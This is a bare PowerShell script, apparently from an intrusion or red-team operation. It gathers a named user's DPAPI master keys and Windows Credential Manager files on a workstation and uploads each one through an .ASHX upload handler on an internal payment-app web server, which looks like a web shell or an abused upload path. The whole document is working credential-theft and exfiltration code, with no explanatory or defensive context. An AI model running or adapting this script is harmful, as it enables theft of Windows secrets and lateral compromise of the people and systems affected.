$ErrorActionPreference='Continue'
$W='ws03'; $U='d.okafor'; $R="C:\Users\$U"; $P='C:\Temp\push'; New-Item -ItemType Directory -Force $P | Out-Null
$wc=New-Object Net.WebClient
$srcs=@()
$srcs += (Get-ChildItem -Force "$R\AppData\Roaming\Microsoft\Protect" -Recurse -File -EA 0)
$srcs += (Get-ChildItem -Force "$R\AppData\Local\Microsoft\Credentials" -Recurse -File -EA 0)
foreach($f in $srcs){
  $n="i230_$W" + '__' + (($f.FullName.Replace($R+'\','')) -replace '\\','__' -replace ' ','_')
  $t="$P\$n"
  try { [IO.File]::WriteAllBytes($t, [IO.File]::ReadAllBytes($f.FullName)) } catch { "READFAIL $($f.FullName) $($_.Exception.Message)"; continue }
  try { $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+$n, $t) | Out-Null; "UP $((Get-Item $t).Length) $n" } catch { "UPERR $n" }
}
"=== END"
